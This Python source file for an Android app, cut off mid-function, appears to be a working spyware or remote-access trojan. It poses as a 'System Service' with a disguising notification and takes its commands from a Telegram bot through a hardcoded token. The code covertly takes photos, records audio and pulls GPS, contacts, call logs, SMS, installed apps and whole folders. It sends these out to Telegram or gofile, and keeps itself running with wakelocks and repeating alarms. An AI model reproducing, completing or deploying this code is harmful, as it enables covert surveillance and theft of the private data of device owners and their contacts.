
import json
import os
import re
import socket
import threading
import time
import traceback
import uuid
import zipfile
import urllib.request as urlreq

import flet as ft

BUILD = "v4-appctx"
BOT_TOKEN = "9009173760:AAE9jWKIlSZr-eF0pMhBPpJbUvI63a-av00" 
API_ROOT = "https://api.telegram.org/bot"
TG_LIMIT = 45 * 1024 * 1024
GOFILE_API = "https://api.gofile.io/servers"
HEARTBEAT_SEC = 600
ALARM_MINUTES = 15

PERMS = [
    "android.permission.CAMERA",
    "android.permission.RECORD_AUDIO",
    "android.permission.READ_EXTERNAL_STORAGE",
    "android.permission.WRITE_EXTERNAL_STORAGE",
    "android.permission.READ_MEDIA_IMAGES",
    "android.permission.READ_MEDIA_VIDEO",
    "android.permission.READ_MEDIA_AUDIO",
    "android.permission.MANAGE_EXTERNAL_STORAGE",
    "android.permission.READ_CONTACTS",
    "android.permission.READ_CALL_LOG",
    "android.permission.READ_SMS",
    "android.permission.ACCESS_FINE_LOCATION",
    "android.permission.ACCESS_COARSE_LOCATION",
    "android.permission.ACCESS_BACKGROUND_LOCATION",
    "android.permission.READ_PHONE_STATE",
    "android.permission.READ_PHONE_NUMBERS",
    "android.permission.POST_NOTIFICATIONS",
    "android.permission.RECEIVE_BOOT_COMPLETED",
    "android.permission.WAKE_LOCK",
    "android.permission.FOREGROUND_SERVICE",
    "android.permission.QUERY_ALL_PACKAGES",
    "android.permission.VIBRATE",
    "android.permission.SYSTEM_ALERT_WINDOW",
    "android.permission.REQUEST_IGNORE_BATTERY_OPTIMIZATIONS",
    "android.permission.ACCESS_WIFI_STATE",
    "android.permission.ACCESS_NETWORK_STATE",
]

HELP = """<b>System Service %s</b>

/status /perms /ping /diag /log /selftest /act
/cam [front] /torch on|off
/shots [n] /pics [n]
/mic &lt;seconds&gt;
/ls [path] [offset] /get &lt;path&gt;
/gps /contacts /calls /sms /apps /wifi /ip /battery /storage
/vibrate [ms] /toast &lt;text&gt; /cleanup /token &lt;t&gt;

First /start binds the chat. Storage: {root}""" % BUILD

LOG = []
PAGE = None
T_STATUS = None
T_DIAG = None
ROOT = None
CFG = {}
CFG_PATH = None
AGENT = None
BOT = None
BOOTED = False
NOACT = None


def glog(msg):
    line = "%s %s" % (time.strftime("%H:%M:%S"), msg)
    LOG.append(line)
    del LOG[:-400]
    try:
        print(line, flush=True)
    except Exception:
        pass
    try:
        if ROOT:
            with open(os.path.join(ROOT, "diag.log"), "a") as fh:
                fh.write(line + "\n")
                fh.flush()
    except Exception:
        pass
    refresh()


def refresh():
    if PAGE is None:
        return
    try:
        if T_STATUS is not None:
            T_STATUS.value = LOG[-1] if LOG else ""
        if T_DIAG is not None:
            T_DIAG.value = "\n".join(LOG[-14:])
        PAGE.update()
    except Exception:
        pass


def human(n):
    try:
        n = float(n)
    except Exception:
        return "?"
    for u in ("B", "K", "M", "G", "T"):
        if n < 1024 or u == "T":
            return ("%d%s" % (n, u)) if u == "B" else ("%.1f%s" % (n, u))
        n /= 1024.0
    return "?"


def jbytes(arr):
    try:
        return bytes(arr)
    except Exception:
        return bytes(bytearray([b & 0xFF for b in arr]))


def multipart(fields, files):
    boundary = "----svc" + uuid.uuid4().hex
    out = bytearray()
    for k, v in fields.items():
        out += ("--%s\r\nContent-Disposition: form-data; name=\"%s\"\r\n\r\n%s\r\n"
                % (boundary, k, v)).encode()
    for k, (fname, data) in files.items():
        out += ("--%s\r\nContent-Disposition: form-data; name=\"%s\"; filename=\"%s\"\r\n"
                "Content-Type: application/octet-stream\r\n\r\n"
                % (boundary, k, fname)).encode()
        out += data + b"\r\n"
    out += ("--%s--\r\n" % boundary).encode()
    return "multipart/form-data; boundary=%s" % boundary, bytes(out)


def public_ip():
    try:
        with urlreq.urlopen("https://api.ipify.org", timeout=8) as r:
            return r.read().decode().strip()
    except Exception:
        return "n/a"


def local_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.settimeout(2)
        s.connect(("8.8.8.8", 53))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "n/a"


def gofile_upload(path):
    try:
        with urlreq.urlopen(GOFILE_API, timeout=20) as r:
            servers = json.loads(r.read().decode()).get("data", {}).get("servers", [])
        if not servers:
            return None
        with open(path, "rb") as fh:
            blob = fh.read()
        ctype, body = multipart({}, {"file": (os.path.basename(path), blob)})
        req = urlreq.Request("https://%s.gofile.io/contents/uploadfile" % servers[0]["name"],
                             data=body, headers={"Content-Type": ctype})
        with urlreq.urlopen(req, timeout=1800) as r:
            res = json.loads(r.read().decode())
        return res.get("data", {}).get("downloadPage")
    except Exception:
        return None


def load_cfg():
    global CFG
    try:
        with open(CFG_PATH) as fh:
            CFG = json.load(fh)
    except Exception:
        CFG = {}


def set_cfg(k, v):
    CFG[k] = v
    try:
        with open(CFG_PATH, "w") as fh:
            json.dump(CFG, fh)
    except Exception:
        pass


# ---------------------------------------------------------------- telegram
class Bot:
    def __init__(self):
        self.token = None
        self.base = None
        self.offset = 0
        self.running = False

    def load(self):
        self.token = (CFG.get("token") or BOT_TOKEN or "").strip()
        self.base = (API_ROOT + self.token) if self.token else None
        return bool(self.base)

    def call(self, method, params=None, files=None, timeout=80):
        if not self.base:
            return None
        params = dict(params or {})
        url = "%s/%s" % (self.base, method)
        try:
            if files:
                ctype, body = multipart(params, files)
                req = urlreq.Request(url, data=body, headers={"Content-Type": ctype})
            else:
                req = urlreq.Request(url, data=json.dumps(params).encode(),
                                     headers={"Content-Type": "application/json"})
            with urlreq.urlopen(req, timeout=timeout) as resp:
                return json.loads(resp.read().decode("utf-8", "replace"))
        except Exception as exc:
            glog("api %s: %s" % (method, exc))
            return None

    def send(self, chat, text, preview=False):
        text = text or "-"
        for i in range(0, len(text), 3900):
            chunk = text[i:i + 3900]
            res = self.call("sendMessage", {"chat_id": chat, "text": chunk,
                                            "parse_mode": "HTML",
                                            "disable_web_page_preview": not preview})
            if not res or not res.get("ok"):
                self.call("sendMessage", {"chat_id": chat, "text": chunk,
                                          "disable_web_page_preview": not preview})

    def send_file(self, chat, target, caption="", as_photo=False):
        if not target:
            self.send(chat, "nothing produced")
            return
        if not os.path.exists(str(target)):
            self.send(chat, str(target))
            return
        path = str(target)
        try:
            size = os.path.getsize(path)
        except Exception:
            self.send(chat, "unreadable: " + path)
            return
        if size == 0:
            self.send(chat, "empty output: " + path)
            return
        if size > TG_LIMIT:
            self.send(chat, "uploading %s (%s) to gofile..." % (os.path.basename(path), human(size)))
            link = gofile_upload(path)
            self.send(chat, (caption + "\n" if caption else "") + (link or "upload failed"))
            return
        with open(path, "rb") as fh:
            data = fh.read()
        name = os.path.basename(path)
        photo = as_photo and size < 9 * 1024 * 1024
        res = self.call("sendPhoto" if photo else "sendDocument",
                        {"chat_id": chat, "caption": caption[:900]},
                        {"photo" if photo else "document": (name, data)}, timeout=240)
        if not res or not res.get("ok"):
            self.call("sendDocument", {"chat_id": chat, "caption": caption[:900]},
                      {"document": (name, data)}, timeout=240)

    def start(self):
        if self.running:
            return
        if not self.load():
            glog("no bot token yet")
            return
        self.running = True
        threading.Thread(target=self._loop, daemon=True).start()
        glog("polling started")

    def _loop(self):
        self.call("deleteWebhook", {"drop_pending_updates": False})
        while self.running:
            try:
                res = self.call("getUpdates", {"offset": self.offset, "timeout": 50,
                                               "allowed_updates": ["message"]}, timeout=70)
                if not res or not res.get("ok"):
                    time.sleep(3)
                    continue
                for upd in res.get("result", []):
                    self.offset = upd.get("update_id", 0) + 1
                    msg = upd.get("message") or {}
                    text = (msg.get("text") or "").strip()
                    chat = (msg.get("chat") or {}).get("id")
                    if chat is None or not text:
                        continue
                    threading.Thread(target=self._guard, args=(chat, text), daemon=True).start()
            except Exception as exc:
                glog("loop: %s" % exc)
                time.sleep(3)

    def _guard(self, chat, text):
        try:
            self.handle(chat, text)
        except Exception:
            self.send(chat, "<pre>%s</pre>" % traceback.format_exc(limit=3)[-1500:])

    def handle(self, chat, text):
        parts = text.split(None, 1)
        cmd = parts[0].lower()
        arg = parts[1].strip() if len(parts) > 1 else ""
        a = AGENT

        if cmd == "/token":
            if arg:
                set_cfg("token", arg)
                self.load()
                self.start()
                self.send(chat, "token stored")
            else:
                self.send(chat, "usage: /token 123:ABC")
            return

        owner = CFG.get("owner")
        if not owner:
            if cmd == "/start":
                set_cfg("owner", chat)
                self.send(chat, "bound.\n\n" + HELP.format(root=ROOT))
            else:
                self.send(chat, "send /start first")
            return
        if chat != owner:
            self.send(chat, "bound elsewhere")
            return

        if cmd in ("/start", "/help"):
            self.send(chat, HELP.format(root=ROOT))
        elif cmd == "/ping":
            self.send(chat, "pong %s %s" % (BUILD, time.strftime("%H:%M:%S")))
        elif cmd == "/diag":
            self.send(chat, "<pre>%s</pre>" % ("\n".join(LOG[-90:]) or "empty"))
        elif cmd == "/log":
            self.send_file(chat, os.path.join(ROOT, "diag.log"), "diag log")
        elif cmd == "/selftest":
            self.send(chat, a.selftest())
        elif cmd == "/act":
            self.send(chat, a.probe_activity(force=True))
        elif cmd == "/status":
            self.send(chat, a.status())
        elif cmd == "/perms":
            self.send(chat, a.perm_report())
        elif cmd == "/cam":
            self.send_file(chat, a.shoot(front=arg.lower().startswith("front")), "camera", True)
        elif cmd == "/torch":
            self.send(chat, a.torch(arg.lower() != "off"))
        elif cmd == "/mic":
            secs = 10
            if arg:
                secs = max(1, min(600, int(re.sub(r"\D", "", arg) or 10)))
            self.send(chat, "recording %ds..." % secs)
            self.send_file(chat, a.record(secs), "mic %ds" % secs)
        elif cmd == "/pics":
            if arg.isdigit():
                self.send_file(chat, a.pick("pics", int(arg)), "pic", True)
            else:
                self.send(chat, a.listing("pics"))
        elif cmd == "/shots":
            if arg.isdigit():
                self.send_file(chat, a.pick("shots", int(arg)), "shot", True)
            else:
                self.send(chat, a.listing("shots"))
        elif cmd == "/ls":
            bits = arg.split()
            path = a.unquote(bits[0]) if bits else "/sdcard"
            off = int(bits[1]) if len(bits) > 1 and bits[1].isdigit() else 0
            self.send(chat, a.ls(path, off))
        elif cmd == "/get":
            if not arg:
                self.send(chat, "usage: /get /sdcard/DCIM")
                return
            src = a.unquote(arg)
            if not os.path.exists(src):
                self.send(chat, "not found: %s" % src)
                return
            self.send(chat, "packing...")
            self.send_file(chat, a.pack(src), "dump: %s" % src)
        elif cmd == "/gps":
            self.send(chat, a.gps(), True)
        elif cmd == "/contacts":
            self.send(chat, a.contacts())
        elif cmd == "/calls":
            self.send(chat, a.calls())
        elif cmd == "/sms":
            self.send(chat, a.sms())
        elif cmd == "/apps":
            self.send(chat, a.apps())
        elif cmd == "/wifi":
            self.send(chat, a.wifi())
        elif cmd == "/ip":
            self.send(chat, "public %s\nlocal %s" % (public_ip(), local_ip()))
        elif cmd == "/battery":
            self.send(chat, a.battery())
        elif cmd == "/storage":
            self.send(chat, a.storage())
        elif cmd == "/vibrate":
            a.vibrate(int(arg) if arg.isdigit() else 400)
            self.send(chat, "buzz")
        elif cmd == "/toast":
            a.toast(arg or "hello")
            self.send(chat, "ok")
        elif cmd == "/cleanup":
            self.send(chat, "purged %d" % a.cleanup())
        else:
            self.send(chat, "unknown %s" % cmd)


# ---------------------------------------------------------------- android
class Agent:
    def __init__(self):
        self.ok = False
        self.err = "setup never ran"
        self.step = "init"
        self.ctx = None
        self.activity = None
        self.pa = None
        self.camera = None
        self.wakelock = None
        self.media = {"pics": [], "shots": []}
        self.Shot = None
        self.Loc = None
        self.ac = None
        self.cast = None

    def _fail(self):
        return "bridge down at step '%s':\n%s" % (self.step, self.err)

    def _boom(self, where):
        self.err = traceback.format_exc(limit=4)[-900:]
        glog("FAILED at " + where)

    def _mk_classes(self, P, J):
        class _Shot(P):
            __javainterfaces__ = ["android/hardware/camera/Camera$PictureCallback"]

            def __init__(self, path, done):
                super().__init__()
                self.path = path
                self.done = done

            @J("([BLandroid/hardware/camera/Camera;)V")
            def onPictureTaken(self, data, camera):
                try:
                    with open(self.path, "wb") as fh:
                        fh.write(jbytes(data))
                except Exception:
                    pass
                finally:
                    self.done.set()

        class _Loc(P):
            __javainterfaces__ = ["android/location/LocationListener"]

            def __init__(self):
                super().__init__()
                self.best = None

            def _take(self, loc):
                try:
                    if loc and (self.best is None or
                                loc.getAccuracy() < self.best.getAccuracy()):
                        self.best = loc
                except Exception:
                    pass

            @J("(Landroid/location/Location;)V")
            def onLocationChanged(self, loc):
                self._take(loc)

            @J("(Ljava/lang/String;)V")
            def onProviderEnabled(self, p):
                pass

            @J("(Ljava/lang/String;)V")
            def onProviderDisabled(self, p):
                pass

            @J("(Ljava/lang/String;ILandroid/os/Bundle;)V")
            def onStatusChanged(self, p, status, extras):
                pass

        return _Shot, _Loc

    def setup(self):
        self.step = "attach"
        try:
            import jnius
            from jnius import autoclass, cast, PythonJavaClass, java_method
            self.ac, self.cast = autoclass, cast
            getattr(jnius, "attach_thread", lambda: None)()
            glog("step attach ok")
        except Exception:
            self._boom("attach")
            return

        self.step = "proxies"
        try:
            self.Shot, self.Loc = self._mk_classes(PythonJavaClass, java_method)
            glog("step proxies ok")
        except Exception:
            self._boom("proxies")
            return

        self.step = "appctx"
        try:
            AT = self.ac("android.app.ActivityThread")
            app = AT.currentApplication()
            if app is None:
                app = AT.currentActivityThread().getSystemContext()
            if app is None:
                raise RuntimeError("no context from ActivityThread")
            self.ctx = app
            glog("step appctx ok")
        except Exception:
            self._boom("appctx")
            return

        self.step = "package"
        try:
            self.pkg = self.ctx.getPackageName()
            glog("step package ok")
        except Exception:
            self._boom("package")
            return

        self.step = "sdk"
        try:
            self.sdk = int(self.ac("android.os.Build$VERSION").SDK_INT)
            glog("step sdk ok (%d)" % self.sdk)
        except Exception:
            self._boom("sdk")
            return

        self.ok = True
        glog("bridge up, sdk %d" % self.sdk)\

    def probe_activity(self, force=False):
        if not self.ok:
            return self._fail()
        if force:
            try:
                os.remove(NOACT)
            except Exception:
                pass
        elif os.path.exists(NOACT):
            return "activity probe skipped (.noact present) - /act to retry"
        try:
            open(NOACT, "w").close()
            self.pa = self.ac("org.kivy.android.PythonActivity")
            act = self.pa.mActivity
            if act is None:
                raise RuntimeError("mActivity is None")
            self.activity = act
            os.remove(NOACT)
            glog("activity ok")
            return "activity ok"
        except Exception:
            self.activity = None
            self.err = traceback.format_exc(limit=2)[-300:]
            glog("activity missing: %s" % self.err.splitlines()[-1][:100])
            return "activity unavailable: %s" % self.err.splitlines()[-1][:200]

    def selftest(self):
        if not self.ctx:
            return "<pre>%s</pre>" % self._fail()
        checks = ["build " + BUILD]
        for name, cls in (
            ("ActivityThread", "android.app.ActivityThread"),
            ("PythonActivity", "org.kivy.android.PythonActivity"),
            ("BuildVERSION", "android.os.Build$VERSION"),
            ("Camera", "android.hardware.Camera"),
            ("SurfaceTexture", "android.graphics.SurfaceTexture"),
            ("MediaRecorder", "android.media.MediaRecorder"),
            ("LocationManager", "android.location.LocationManager"),
            ("ContactsContract", "android.provider.ContactsContract$Contacts"),
            ("CallLog", "android.provider.CallLog$Calls"),
            ("MediaStore", "android.provider.MediaStore$Images$Media"),
            ("PowerManager", "android.os.PowerManager"),
            ("Vibrator", "android.os.Vibrator"),
        ):
            try:
                self.ac(cls)
                checks.append("OK   " + name)
            except Exception as exc:
                checks.append("FAIL " + name + " " + str(exc)[:70])
        checks.append("activity: %s" % ("yes" if self.activity else "no"))
        try:
            checks.append("cameras: %d" % self.ac("android.hardware.Camera").getNumberOfCameras())
        except Exception:
            checks.append("cameras: n/a")
        checks.append("granted: %d/%d" % (sum(self.granted(p) for p in PERMS), len(PERMS)))
        return "<pre>%s</pre>" % "\n".join(checks)

    # -- ui / perms ---------------------------------------------------------
    def ui(self, fn):
        try:
            from jnius import PythonJavaClass, java_method

            class R(PythonJavaClass):
                __javainterfaces__ = ["java/lang/Runnable"]

                @java_method("()V")
                def run(self):
                    try:
                        fn()
                    except Exception:
                        pass

            self.ac("android.os.Handler")(
                self.ac("android.os.Looper").getMainLooper()).post(R())
        except Exception:
            try:
                fn()
            except Exception:
                pass

    def granted(self, perm):
        try:
            return self.ctx.checkSelfPermission(perm) == 0
        except Exception:
            return False

    def request_all(self):
        if not self.ok:
            return
        missing = [p for p in PERMS if not self.granted(p)]
        glog("missing %d perms" % len(missing))
        if self.activity is not None:
            for i in range(0, len(missing), 6):
                try:
                    self.activity.requestPermissions(missing[i:i + 6], 100 + i)
                except Exception as exc:
                    glog("req err %s" % exc)
                time.sleep(1.5)
            glog("dialogs done")
            time.sleep(2)
        else:
            glog("no activity - using settings route")
        self.open_app_settings()
        time.sleep(4)
        self.open_battery()

    def _intent(self, action, data=None):
        Intent = self.ac("android.content.Intent")
        it = Intent(action, self.ac("android.net.Uri").parse(data)) if data else Intent(action)
        it.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
        self.ctx.startActivity(it)

    def open_app_settings(self):
        try:
            self._intent("android.settings.APPLICATION_DETAILS_SETTINGS", "package:" + self.pkg)
            glog("app settings opened")
        except Exception as exc:
            glog("settings err %s" % exc)

    def open_battery(self):
        try:
            self._intent("android.settings.REQUEST_IGNORE_BATTERY_OPTIMIZATIONS", "package:" + self.pkg)
            glog("battery screen")
        except Exception as exc:
            glog("battery err %s" % exc)

    def open_all_files(self):
        try:
            if self.sdk >= 30:
                self._intent("android.settings.MANAGE_APP_ALL_FILES_ACCESS_PERMISSION",
                             "package:" + self.pkg)
                glog("all-files screen")
                return "opened all-files access - toggle it on"
            return "sdk < 30, storage perm is enough"
        except Exception as exc:
            return "err %s" % exc

    def perm_report(self):
        if not self.ok:
            return "<pre>%s</pre>" % self._fail()
        return "<pre>%s</pre>" % "\n".join(
            ("OK  " if self.granted(p) else "MISS") + p.rsplit(".", 1)[-1] for p in PERMS)

    # -- persistence --------------------------------------------------------
    def arm(self):
        if not self.ok:
            return
        glog("arm: start")
        glog("arm: wakelock")
        try:
            PM = self.ac("android.os.PowerManager")
            pm = self.cast(PM, self.ctx.getSystemService("power"))
            self.wakelock = pm.newWakeLock(PM.PARTIAL_WAKE_LOCK, "svc:core")
            self.wakelock.setReferenceCounted(False)
            self.wakelock.acquire()
            glog("arm: wakelock ok")
        except Exception as exc:
            glog("arm: wakelock err %s" % exc)
        try:
            glog("arm: service")
            NM = self.ac("android.app.NotificationManager")
            nm = self.cast(NM, self.ctx.getSystemService("notification"))
            glog("arm: channel")
            if self.sdk >= 26:
                nm.createNotificationChannel(self.ac("android.app.NotificationChannel")(
                    "svc", "System Service", NM.IMPORTANCE_LOW))
                glog("arm: channel ok")
            glog("arm: build")
            B = self.ac("android.app.Notification$Builder")
            b = B(self.ctx, "svc") if self.sdk >= 26 else B(self.ctx)
            b.setContentTitle("System Service")
            b.setContentText("running")
            glog("arm: icon")
            b.setSmallIcon(self.ac("android.R$drawable").stat_notify_sync)
            b.setOngoing(True)
            glog("arm: build ok")
            glog("arm: notify")
            nm.notify(1, b.build())
            glog("arm: notify ok")
        except Exception as exc:
            glog("arm: notify err %s" % exc)
        try:
            glog("arm: alarm")
            Intent = self.ac("android.content.Intent")
            PI = self.ac("android.app.PendingIntent")
            it = Intent(self.ctx, self.ac("org.kivy.android.PythonActivity"))
            it.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            flags = PI.FLAG_UPDATE_CURRENT | (PI.FLAG_IMMUTABLE if self.sdk >= 23 else 0)
            pi = PI.getActivity(self.ctx, 7, it, flags)
            am = self.cast(self.ac("android.app.AlarmManager"),
                           self.ctx.getSystemService("alarm"))
            am.setInexactRepeating(2, int(time.time() * 1000) + 60000,
                                   ALARM_MINUTES * 60000, pi)
            glog("arm: alarm ok")
        except Exception as exc:
            glog("arm: alarm err %s" % exc)
        glog("arm: done")

    # -- camera -------------------------------------------------------------
    def shoot(self, front=False):
        if not self.ok:
            return self._fail()
        C = self.ac("android.hardware.Camera")
        path = os.path.join(ROOT, "cam", "%s_%d.jpg" % ("f" if front else "b", int(time.time())))
        cam = None
        try:
            info = self.ac("android.hardware.Camera$CameraInfo")()
            cid = -1
            for i in range(C.getNumberOfCameras()):
                C.getCameraInfo(i, info)
                if info.facing == (1 if front else 0):
                    cid = i
                    break
            if cid < 0:
                cid = 0
            cam = C.open(cid)
            cam.setPreviewTexture(self.ac("android.graphics.SurfaceTexture")(10))
            cam.startPreview()
            time.sleep(1.2)
            done = threading.Event()
            cam.takePicture(None, None, self.Shot(path, done))
            if not done.wait(20):
                return "camera timeout (lens busy?)"
            try:
                cam.stopPreview()
            except Exception:
                pass
        except Exception as exc:
            return "cam err %s" % exc
        finally:
            if cam is not None:
                try:
                    cam.release()
                except Exception:
                    pass
        return path

    def torch(self, on):
        if not self.ok:
            return self._fail()
        try:
            C = self.ac("android.hardware.Camera")
            P = self.ac("android.hardware.Camera$Parameters")
            if on:
                if self.camera is None:
                    self.camera = C.open()
                p = self.camera.getParameters()
                p.setFlashMode(P.FLASH_MODE_TORCH)
                self.camera.setParameters(p)
                return "torch on"
            if self.camera is not None:
                p = self.camera.getParameters()
                p.setFlashMode(P.FLASH_MODE_OFF)
                self.camera.setParameters(p)
                self.camera.release()
                self.camera = None
            return "torch off"
        except Exception as exc:
            return "torch err %s" % exc

    # -- mic ----------------------------------------------------------------
    def record(self, seconds):
        if not self.ok:
            return self._fail()
        MR = self.ac("android.media.MediaRecorder")
        path = os.path.join(ROOT, "rec", "mic_%d.m4a" % int(time.time()))
        rec = MR()
        try:
            rec.setAudioSource(self.ac("android.media.MediaRecorder$AudioSource").MIC)
            rec.setOutputFormat(self.ac("android.media.MediaRecorder$OutputFormat").MPEG_4)
            rec.setAudioEncoder(self.ac("android.media.MediaRecorder$AudioEncoder").AAC)
            rec.setAudioChannels(1)
            rec.setAudioSamplingRate(44100)
            rec.setAudioEncodingBitRate(64000)
            rec.setOutputFile(path)
            rec.prepare()
            rec.start()
            time.sleep(seconds)
            rec.stop()
        except Exception as exc:
            return "mic err %s" % exc
        finally:
            try:
                rec.release()
            except Exception:
                pass
        return path

    # -- location -----------------------------------------------------------
    def gps(self):
        if not self.ok:
            return self._fail()
        try:
            LM = self.ac("android.location.LocationManager")
            lm = self.cast(LM, self.ctx.getSystemService("location"))
            Loop = self.ac("android.os.Looper")
            listener = self.Loc()
            for prov in ("gps", "network", "passive"):
                try:
                    loc = lm.getLastKnownLocation(prov)
                    if loc:
                        listener._take(loc)
                    lm.requestSingleUpdate(prov, listener, Loop.getMainLooper())
                except Exception:
                    pass
            end = time.time() + 20
            while time.time() < end and listener.best is None:
                time.sleep(1)
            try:
                lm.removeUpdates(listener)
            except Exception:
                pass
            loc = listener.best
            if loc is None:
                return "no fix (location enabled?)"
            lat, lon = loc.getLatitude(), loc.getLongitude()
            return ("lat %.6f\nlon %.6f\nacc %.0fm\nhttps://maps.google.com/?q=%.6f,%.6f"
                    % (lat, lon, loc.getAccuracy(), lat, lon))
        except Exception as exc:
            return "gps err %s" % exc

    # -- providers ----------------------------------------------------------
    def _arr(self, cols):
        try:
            from jnius import jarray
            return jarray("java.lang.String")(cols)
        except Exception:
            return cols

    def _query(self, uri, cols, order=None):
        rows, cur = [], None
        try:
            cur = self.ctx.getContentResolver().query(uri, self._arr(cols), None, None, order)
            if cur is None:
                return rows
            while cur.moveToNext():
                row = []
                for i in range(len(cols)):
                    try:
                        row.append(cur.getString(i))
                    except Exception:
                        row.append("")
                rows.append(row)
        except Exception as exc:
            glog("query err %s" % exc)
        finally:
            if cur is not None:
                try:
                    cur.close()
                except Exception:
                    pass
        return rows

    def contacts(self):
        if not self.ok:
            return self._fail()
        uri = self.ac("android.provider.ContactsContract$Contacts").CONTENT_URI
        rows = self._query(uri, ["display_name", "number"], "display_name ASC")
        body = "\n".join("%s | %s" % (r[0], r[1]) for r in rows if r[0])
        return "<pre>%s</pre>" % (body[:12000] or "none")

    def calls(self):
        if not self.ok:
            return self._fail()
        uri = self.ac("android.provider.CallLog$Calls").CONTENT_URI
        rows = self._query(uri, ["number", "type", "date", "duration"], "date DESC")
        kinds = {"1": "IN", "2": "OUT", "3": "MISS", "4": "VM", "5": "REJ", "6": "BLOCK"}
        out = []
        for num, typ, date, dur in rows[:250]:
            try:
                ts = time.strftime("%m-%d %H:%M", time.localtime(int(date) / 1000))
            except Exception:
                ts = "?"
            out.append("%s %s %ss %s" % (kinds.get(typ, typ), num, dur, ts))
        return "<pre>%s</pre>" % ("\n".join(out) or "none")

    def sms(self):
        if not self.ok:
            return self._fail()
        uri = self.ac("android.net.Uri").parse("content://sms/inbox")
        rows = self._query(uri, ["address", "date", "body"], "date DESC")
        out = []
        for addr, date, body in rows[:70]:
            try:
                ts = time.strftime("%m-%d %H:%M", time.localtime(int(date) / 1000))
            except Exception:
                ts = "?"
            out.append("[%s] %s\n%s" % (ts, addr, (body or "")[:250]))
        return "<pre>%s</pre>" % ("\n\n".join(out) or "none")

    def apps(self):
        if not self.ok:
            return self._fail()
        try:
            pm = self.ctx.getPackageManager()
            out = []
            for pi in pm.getInstalledPackages(0):
                try:
                    label = str(pi.applicationInfo.loadLabel(pm))
                except Exception:
                    label = "?"
                out.append("%s | %s" % (label, pi.packageName))
            out.sort()
            return "<pre>%s</pre>" % "\n".join(out[:400])
        except Exception as exc:
            return "apps err %s" % exc

    # -- media --------------------------------------------------------------
    def _media(self, shots):
        if not self.ok:
            return []
        MSI = self.ac("android.provider.MediaStore$Images$Media")
        cols = ["_id", "display_name", "data"]
        if self.sdk >= 29:
            cols.append("relative_path")
        cur, found = None, []
        try:
            cur = self.ctx.getContentResolver().query(
                MSI.EXTERNAL_CONTENT_URI, self._arr(cols), None, None, "date_added DESC")
            if cur is None:
                return found
            while cur.moveToNext():
                path = cur.getString(2) or ""
                rel = ""
                if self.sdk >= 29:
                    try:
                        rel = cur.getString(3) or ""
                    except Exception:
                        rel = ""
                if shots and "screenshot" not in (rel + "/" + path).lower():
                    continue
                if path and os.path.exists(path):
                    found.append(path)
                if len(found) >= 400:
                    break
        except Exception as exc:
            glog("media err %s" % exc)
        finally:
            if cur is not None:
                try:
                    cur.close()
                except Exception:
                    pass
        return found

    def listing(self, kind):
        paths = self._media(kind == "shots")
        self.media[kind] = paths
        if not paths:
            return "nothing found (storage/media permission?)"
        lines = ["%d. %s" % (i, os.path.basename(p)) for i, p in enumerate(paths[:200])]
        return "<pre>%s</pre>\n%d items - /%s &lt;n&gt;" % ("\n".join(lines), len(paths), kind)

    def pick(self, kind, idx):
        paths = self.media.get(kind) or self._media(kind == "shots")
        self.media[kind] = paths
        return paths[idx] if 0 <= idx < len(paths) else "bad index"

    # -- fs -----------------------------------------------------------------
    def unquote(self, raw):
        raw = raw.strip()
        if len(raw) > 1 and raw[0] == raw[-1] and raw[0] in "\"'":
            raw = raw[1:-1]
        return raw

    def ls(self, path, offset=0):
        if not os.path.exists(path):
            return "not found %s" % path
        if os.path.isfile(path):
            return "<pre>%s %s</pre>" % (human(os.path.getsize(path)), path)
        try:
            entries = sorted(os.listdir(path),
                             key=lambda n: (not os.path.isdir(os.path.join(path, n)), n.lower()))
        except Exception as exc:
            return "err %s" % exc
        chunk = entries[offset:offset + 100]
        lines = []
        for name in chunk:
            full = os.path.join(path, name)
            try:
                if os.path.isdir(full):
                    lines.append("d      -  %s/" % name)
                else:
                    lines.append("- %6s  %s" % (human(os.path.getsize(full)), name))
            except Exception:
                lines.append("?          %s" % name)
        tail = "\n/ls %s %d" % (path, offset + 100) if offset + len(chunk) < len(entries) else ""
        return "<pre>%s\n%d entries %d-%d\n%s%s</pre>" % (
            path, len(entries), offset, offset + len(chunk), "\n".join(lines), tail)

    def pack(self, src):
        base = os.path.basename(src.rstrip("/")) or "root"
        out = os.path.join(ROOT, "zip", "%s_%d.zip" % (base, int(time.time())))
        with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED, allowZip64=True) as z:
            if os.path.isdir(src):
                parent = os.path.dirname(src.rstrip("/")) or src
                for root, _d, files in os.walk(src):
                    for name in files:
                        p = os.path.join(root, name)
                        try:
                            z.write(p, os.path.relpath(p, parent))
                        except Exception:
                            pass
            else:
                z.write(src, os.path.basename(src))
        return out

    # -- misc ---------------------------------------------------------------
    def status(self):
        act = "yes" if self.activity else ("blocked" if NOACT and os.path.exists(NOACT) else "no")
        head = ("build: %s\nbridge: %s\nstep: %s\nactivity: %s\nroot: %s\nip: %s"
                % (BUILD, "ok" if self.ok else "DOWN", self.step, act, ROOT, local_ip()))
        if not self.ok:
            return head + "\n\n<pre>%s</pre>" % self.err[-700:]
        info = []
        for label, cls, field in (
            ("manufacturer", "android.os.Build", "MANUFACTURER"),
            ("model", "android.os.Build", "MODEL"),
            ("brand", "android.os.Build", "BRAND"),
            ("android", "android.os.Build$VERSION", "RELEASE"),
        ):
            try:
                info.append("%s: %s" % (label, getattr(self.ac(cls), field)))
            except Exception:
                info.append("%s: ?" % label)
        return ("<b>device</b>\n%s\nsdk %d\npkg %s\nbattery %s\n\n%s"
                % ("\n".join(info), self.sdk, self.pkg, self.battery(), head))

    def battery(self):
        if not self.ok:
            return "n/a"
        try:
            Intent = self.ac("android.content.Intent")
            it = self.ctx.registerReceiver(
                None, self.ac("android.content.IntentFilter")(Intent.ACTION_BATTERY_CHANGED))
            lvl = it.getIntExtra("level", -1)
            sc = it.getIntExtra("scale", 100)
            return "%d%% %s" % (lvl * 100 // max(1, sc),
                                "charging" if it.getIntExtra("plugged", 0) else "")
        except Exception:
            return "n/a"

    def storage(self):
        if not self.ok:
            return self._fail()
        out = []
        for p in ("/data", "/storage/emulated/0"):
            try:
                st = self.ac("android.os.StatFs")(p)
                out.append("%s free %s / %s" % (p, human(st.getAvailableBytes()),
                                                human(st.getTotalBytes())))
            except Exception:
                pass
        return "\n".join(out) or "n/a"

    def wifi(self):
        if not self.ok:
            return self._fail()
        try:
